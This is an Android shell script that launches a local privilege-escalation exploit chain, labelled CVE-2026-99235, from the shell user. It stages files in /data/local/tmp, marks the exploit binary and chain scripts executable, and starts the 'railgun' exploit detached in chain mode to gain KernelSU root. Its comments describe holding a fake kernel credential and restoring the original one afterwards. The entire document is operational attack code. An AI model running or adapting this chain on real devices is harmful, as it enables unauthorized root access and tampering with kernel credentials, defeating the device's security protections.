#!/system/bin/sh
# Launch CVE-2026-99235 as the shell user (uid 2000).
# After the manager loads, the engine verifies KSU su, restores its original
# creds, closes the UHID fds and exits.  If that fails it stays in PARKING
# holding the UHID fake cred: DO NOT KILL IT then; reboot clears everything.
D=${D:-/data/local/tmp/ek99235}
MGR=${MGR:-com.sukisu.nova}
KMI=${KMI:-android16-6.12}

rm -f "$D/run.log" "$D/chain.log" "$D/DONE"
chmod 755 "$D/railgun" "$D/chain.sh" "$D/ksud_from_manager.sh" 2>/dev/null
[ -x "$D/ksud" ] && chmod 755 "$D/ksud"

CMD="D=$D MGR=$MGR KMI=$KMI sh $D/chain.sh"
echo "launching: CVE99235_MODE=chain ... railgun auto 400"
setsid env CVE99235_MODE=chain CVE99235_SLIDE_FILE="$D/slide" CVE99235_CMD="$CMD" \
    "$D/railgun" auto 400 > "$D/run.log" 2>&1 < /dev/null &
echo "pid=$!"
echo "logs: $D/run.log  $D/chain.log"
